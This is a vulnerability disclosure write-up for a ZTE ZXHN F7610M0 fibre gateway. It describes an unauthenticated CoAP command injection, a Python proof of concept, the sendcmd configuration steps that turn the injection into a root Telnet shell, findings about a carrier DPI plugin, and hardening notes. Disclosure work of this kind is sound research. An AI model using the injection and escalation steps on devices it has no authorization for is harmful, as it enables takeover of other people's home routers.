# ZTE ZXHN F7610M0 (China Mobile) — Unauthenticated CoAP Command Injection to Root

> **Language / 语言**: [English](README.md) | [简体中文](README_CN.md)

**Authorized security research on the researcher's own device only.**
No credentials, serial numbers, MAC addresses, public IPs, subscriber data, or
ISP-specific account information are included in this repository. All such
values have been replaced with placeholders.

> **Legal / ethical notice**: This material is published for defensive security
> research and firmware analysis only. Do not use it against any device you do
> not own or have explicit written permission to test. Modifying carrier-managed
> CPE may violate your service agreement and can result in loss of service.
> The author assumes no liability for misuse.

---

## Executive summary

A China Mobile–branded ZTE ZXHN F7610M0 XG-PON ONU (firmware `V2.3.0P1T11`,
`2.6.1-230712`, AArch64) exposes an **unauthenticated CoAP service on UDP/5683**.
One resource, `/qlink/wlantest`, passes a JSON field straight into
`Runtime.exec(new String[]{"/bin/sh", "-c", <field>})`.

Impact chain:

```
UDP/5683 CoAP POST /qlink/wlantest
  {"LinuxOrder": "<arbitrary shell>"}
        |
        v
  OSGi process (uid=osgi, gid=root) runs /bin/sh -c <LinuxOrder>
        |
        v
  read/write config DB via sendcmd -> enable Telnet -> root shell
```

The injected command runs as the `osgi` user (gid `root`), not full root.
Full root is obtained through the device's **own supported configuration
mechanism** (`sendcmd`) — no kernel exploit required.

---

## Target

| Item | Value (redacted) |
|---|---|
| Vendor / model | ZTE ZXHN F7610M0 (China Mobile OEM) |
| Hardware | ZX279131, ARM Cortex-A53, AArch64, 512 MiB RAM |
| Storage | 256 MiB SPI NAND (UBI + JFFS2 partitions) |
| Firmware | `V2.3.0P1Txx` (bootloader `V2.3.0P1Nx`), build tag `230712` |
| Relevant services | HTTP/HTTPS (80/443), Java OSGi gateway (8080), **CoAP (5683/udp)** |
| WAN mode | Bridge (VLAN <REDACTED>) for Internet; separate routed VLAN for TR-069 |

All device-specific identifiers (SN, MAC, WAN VLAN IDs, IP addresses) were
removed from this write-up.

---

## Part 1 — How the vulnerability was found

### 1.1 Conventional checks first (and why they failed)

Before finding the real bug, the usual CPE attack surface was checked:

- Web admin login — password was unknown / changed by the carrier; repeated
  attempts triggered a **login delay lockout** (important lesson: do not brute
  force; a few failures lock the Web UI for 10–30 minutes).
- Well-known vendor default credentials (publicly documented, e.g. the standard
  China Mobile / telecom admin defaults) —
  failed on the Web UI.
- Known backdoor endpoints (`telnetenable.cgi`, `web_shell_cmd.gch`,
  `usbbackup.cmd`, `system.cgi?telnet`) — 404 or empty stubs on this firmware.
- `zteOnu`-style "factory mode" over HTTP — initially mis-tested on port 8080.
  That port turned out to be a carrier Java service, not the factory interface.
  After correcting to port 80, the handshake reached authentication but
  returned HTTP 401 (`Your Auth is wrong, access is denied.`).
- Published CVEs for ZTE HTTPD stack overflows (CVE-2024-45414/45415/45416)
  affect different product lines (H168/E500/Z500 routers) and had no public
  PoC — not applicable here.

**Takeaway**: on modern carrier CPE, the interesting attack surface is often a
custom UDP/OSGi service rather than the HTTP admin panel.

### 1.2 Firmware acquisition and static analysis

A public firmware backup for the same model (different, older revision) was
obtained from a community forum. Note: ZTE does not officially publish ONU
firmware; community dumps are the usual source. Main kernel image was AES-
encrypted (matches U-Boot `verify aes key`), but the **root filesystem was a
plain JFFS2 image** and fully extractable.

Tools used (all reproduced in `scripts/`):

| Tool | Purpose |
|---|---|
| `fwscan.py` | signature / entropy / string scanner (binwalk substitute) |
| `jefferson` | JFFS2 extraction (needed a small patch for Windows: skip `mknod`/symlinks) |
| `ubireader` | UBI volume extraction |
| `PySquashfsImage` | SquashFS extraction from embedded `osgi.img` |
| `classscan.py` | Java `.class` constant-pool string extractor |
| `jawa` | Java bytecode disassembler for a single suspicious method |

Partition map (one particular dump):

```
mtd2  U-Boot environment (plaintext)
mtd7/8 kernel (encrypted)
mtd9/10 osgi_ubifs (UBI)
mtd11 plugin_ubifs (UBI) — OSGi bundles / anti-fraud DPI plugin
mtd12 rootfs (JFFS2, plaintext) — /bin/httpd, telnetd, tr069d, etc.
```

### 1.3 From static analysis to the UDP attack surface

Scanning all extracted OSGi JARs with `classscan.py` revealed:

- A carrier "andlink" bundle containing `Runtime.exec("/bin/sh", "-c", ...)`.
- CoAP resource classes and `/qlink/...` endpoint names.
- A service listening on **UDP/5683** — which had never been scanned in the
  earlier TCP-only port sweep.

The resource list was obtained with an unauthenticated CoAP request:

```
GET coap://<DEVICE>/.well-known/core
```

which exposed resources including:

```
</qlink>;rt="...", </qlink/ack>, </qlink/queryGwExt>, </qlink/request>,
</qlink/searchgw>, </qlink/regist>, </qlink/netinfo>, </qlink/wlantest>,
</gw/query/...>, </basic/regist>, ...
```

`/qlink/queryGwExt` disclosed the device's real firmware version, serial number
and MAC without authentication (all redacted here).

---

## Part 2 — The vulnerability

### 2.1 Root cause

The class implementing `/qlink/wlantest` (bundle `andlink`) was disassembled
with `jawa`. Its `handlePOST` method parses a JSON request and, when certain
keys are present, takes a field and places it into the command array passed to
`Runtime.exec`:

```java
Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", <request-controlled string>});
```

No allow-listing, escaping, or authentication is applied.

### 2.2 Proof of concept

```python
# scripts/coapcli.py — minimal CoAP client, no dependencies
import os
os.environ["ONT_HOST"] = "<YOUR OWN DEVICE>"
from coapcli import request
import json

r = request("post", "qlink/wlantest",
            json.dumps({"LinuxOrder": "echo PWNED"}).encode())
print(r["payload"])   # -> PWNED
```

The command output is returned in the CoAP response. Output larger than roughly
512 bytes is not returned reliably — write results to a temp file and read them
back in small chunks (e.g. `dd bs=1 skip=... count=...`).

Execution identity confirmed with `id`: `uid=<osgi>, gid=0(root)`, i.e. the
Java OSGi process user, group root, no effective capabilities.

### 2.3 Local privilege escalation to full root (supported mechanism)

The shell built into the firmware (`sendcmd`) can read and modify the device
configuration database. Enabling Telnet requires **two** settings — missing the
second one is a common pitfall:

```sh
# 1. Enable LAN Telnet in the config DB
sendcmd 1 DB set TelnetCfg 0 Lan_Enable 1
sendcmd 1 DB set TelnetCfg 0 TSLan_UName root
sendcmd 1 DB set TelnetCfg 0 TSLan_UPwd '<choose-a-password>'
sendcmd 1 DB set TelnetCfg 0 Max_Con_Num 3
sendcmd 1 DB set TelnetCfg 0 InitSecLvl 3

# 2. Open the firewall pin for port 23 (CRITICAL — otherwise no listener)
sendcmd 1 DB set PortControl 3 PortEnable 1

# 3. Persist
sendcmd 1 DB save

# 4. Let the root-owned supervisor (pc) restart telnetd with new config
sendcmd -pc kill <old-telnetd-pid>
```

Then:

```
telnet <DEVICE> 23
login: root
password: <choose-a-password>
# id -> uid=0(root) gid=0(root)
```

Note: killing `telnetd` directly just makes the supervisor restart it with the
**old** configuration. Use `sendcmd -pc kill <pid>` and let the supervisor
reload the saved DB.

---

## Part 3 — Post-exploitation findings (monitoring / privacy)

### 3.1 What was running

Process inventory on the device included (among others):

- `init`, `pc` (process supervisor), `cspd` (config/process daemon)
- `httpd`, `tr069d`, `upnpd`, `dnsmasq`, `smbd`/`nmbd`
- `osgid` → Java OSGi framework (Felix + Jetty + Californium + andlink)
- `mqtt`, `svcabi`, `simulation`, `faultprocd`, `ossagentproc`
- `telnetd`

Network exposure observed: TCP 23/80/443/8080/139/445/58000 (WAN-side TR-069
reverse-management port) and UDP 53/67/5683.

### 3.2 Anti-fraud DPI plugin

An OSGi bundle (`com.chinamobile.smartgateway.cmccdpi`) was active and
**capturing HTTP requests passing through the device CPU** — observed by
watching its config file change within 45 seconds from one captured request to
another, including the full `RequestLine` and `User-Agent`.

The bundle contains reporting endpoints such as:

```
/rest/cmcc_softprobe/home_gateway/realtime
/rest/cmcc_softprobe/home_gateway/periodicmessage
/rest/cmcc_softprobe/home_gateway/bootmessage
/rest/cmcc_softprobe/home_gateway/alarm
/rest/cmcc_softprobe/home_gateway/checkaddress
```

and a list of carrier DPI servers (domains/IPs omitted here).

Storage: only the **most recent** captured request was kept, in a small config
file under the writable `/usr/plugin` UBI partition (overwritten each time) —
no long-term browsing-history log was found on this device.

### 3.3 Bridge mode nuance

The Internet WAN connection was configured as **bridge** (802.1Q VLAN,
`ConnType=4`), so PPPoE was terminated on the downstream router, not the ONU.
Traffic bridged in hardware does not traverse the ONU CPU and therefore is not
visible to this DPI. The DPI captures only traffic that passes through the ONU's
own routing stack (e.g. the separate management LAN). The exact boundary was
inferred from bridge topology and the source address of captured requests —
it was **not** experimentally confirmed with a device behind the router.

### 3.4 TR-069

TR-069 was enabled with a periodic inform interval (~20 h) and a carrier ACS
URL (redacted). The WAN-side TCP/58000 listener was the TR-069 connection-
request endpoint.

---

## Part 4 — Hardening applied (defensive notes)

These are the steps taken on the researcher's own device; they are documented
for defenders who want to understand persistence, not as a universal recipe.

1. **Neutralize TR-069** — set `Tr069Enable=0`, `PeriodicInformEnable=0`, set
   ACS URL to localhost black hole, clear `ConnectionRequestURL`, disable the
   TR-069 WAN connection, and `DB save`.
   - Note: the `tr069d` process is unconditionally respawned by `cspd`; killing
     it alone does not work. Its binary lives on a read-only JFFS2 rootfs.
     On this device the rootfs was remounted read-write and the binary renamed
     to `tr069d.disabled` (with a backup kept). After that the process did not
     return. **This is invasive and may violate a service agreement.**
2. **Stop the DPI plugin** — remove the `cmccdpi.jar` symlink from the writable
   `bdl/` directory, delete its OSGi cache directory, and restart `osgid` so
   the JVM reloads bundles without it. A supervisor process regenerated the
   symlink on restart, but with the cache gone and the config directory locked
   read-only, the plugin did not resume capturing traffic (verified by a 50 s
   observation with no file change).
3. **Lock monitoring directories** — `chmod 555` on the DPI config directory
   and `bdl/`, `chmod 444` on its config files and blacklist, so the OSGi
   process cannot write them back.
4. **Change the Telnet root password** via the config DB and restart `telnetd`
   through the supervisor.

Verification snapshots (redacted) are in `evidence/`.

---

## Part 5 — Files in this repository

```
README.md                    this document
scripts/coapcli.py           minimal CoAP client (GET/POST)
scripts/telnet_cmd.py        telnet command runner for post-exploitation recon
scripts/fwscan.py            firmware signature / entropy / string scanner
scripts/classscan.py         Java class constant-pool scanner
evidence/                    redacted command-output snippets
firmware/                    community firmware dumps + pre-extracted rootfs
                             (Git LFS; see firmware/README.md / README_CN.md — read-only
                             analysis only, do NOT flash)
```

`fwscan.py` and `classscan.py` are generic analysis tools and are safe to run
on any firmware image you are authorized to analyze.

## Part 6 — Defensive takeaways

- Do not expose CoAP/OSGi management services on the LAN without authentication.
- Never build a shell command by concatenating untrusted JSON fields; use
  argument arrays and strict allow-lists.
- Run gateway plugins with least privilege; avoid `gid=root` for Java processes.
- Restrict TR-069 to what is strictly required and monitor for unsolicited ACS
  activity.
- If you find a similar issue, report it to the vendor / carrier through a
  coordinated disclosure channel.
